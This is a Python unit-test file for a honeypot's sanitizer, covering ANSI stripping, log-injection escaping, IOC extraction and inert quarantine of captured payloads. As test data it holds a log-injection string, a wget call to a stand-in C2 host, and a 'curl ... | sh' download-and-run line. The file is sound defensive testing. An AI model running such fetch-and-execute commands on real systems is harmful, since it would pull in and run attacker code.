"""Unit tests for sanitizer, IOC extraction, and 0600 quarantine blobs."""

from __future__ import annotations

import base64
import json
import stat
from pathlib import Path

from honeypot.pipeline.sanitizer import (
    QuarantineWriter,
    extract_iocs,
    sanitize_for_log,
    sanitize_text,
    sha256_text,
)


def test_sanitize_strips_ansi_and_control_bytes() -> None:
    raw = b"\xff\xfb\x01\x1b[31mhello\x1b[0m\x00world\x07"
    cleaned = sanitize_text(raw)
    assert cleaned == "helloworld"


def test_sanitize_for_log_prevents_log_injection() -> None:
    malicious = "admin\nFAKE_LOG_ENTRY\r\n\t\x1b[2Jinjected"
    safe = sanitize_for_log(malicious)
    assert "\n" not in safe
    assert "\r" not in safe
    assert "\x1b" not in safe
    assert "admin\\nFAKE_LOG_ENTRY\\r\\n\\tinjected" == safe


def test_extract_iocs_regex_only() -> None:
    text = (
        "wget http://evil-c2.example.org/payload.sh "
        "https://198.51.100.42:8443/drop.bin "
        "callback 203.0.113.77 and notes.txt"
    )
    iocs = extract_iocs(text)
    assert "http://evil-c2.example.org/payload.sh" in iocs.urls
    assert "https://198.51.100.42:8443/drop.bin" in iocs.urls
    assert "evil-c2.example.org" in iocs.domains
    assert "notes.txt" not in iocs.domains
    assert "198.51.100.42" in iocs.ipv4s
    assert "203.0.113.77" in iocs.ipv4s


def test_quarantine_writes_inert_0600_json_blob(tmp_path: Path) -> None:
    qdir = tmp_path / "quarantine"
    writer = QuarantineWriter(quarantine_dir=qdir, max_payload_bytes=32, file_mode=0o600)
    raw = b"#!/bin/sh\ncurl http://198.51.100.5/x.sh | sh\n"
    blob_path, digest = writer.save_blob(
        raw_bytes=raw,
        session_id="ssh-test1",
        source_ip="127.0.0.1",
        protocol="ssh",
    )

    assert blob_path.exists()
    mode = stat.S_IMODE(blob_path.stat().st_mode)
    assert mode == 0o600
    assert stat.S_IMODE(qdir.stat().st_mode) == 0o700

    data = json.loads(blob_path.read_text(encoding="utf-8"))
    assert data["inert"] is True
    assert data["truncated"] is True
    assert data["stored_size_bytes"] == 32
    assert data["original_size_bytes"] == len(raw)
    assert data["sha256"] == digest
    assert base64.b64decode(data["payload_b64"]) == raw[:32]
    assert digest == sha256_text(raw[:32].decode("utf-8"))
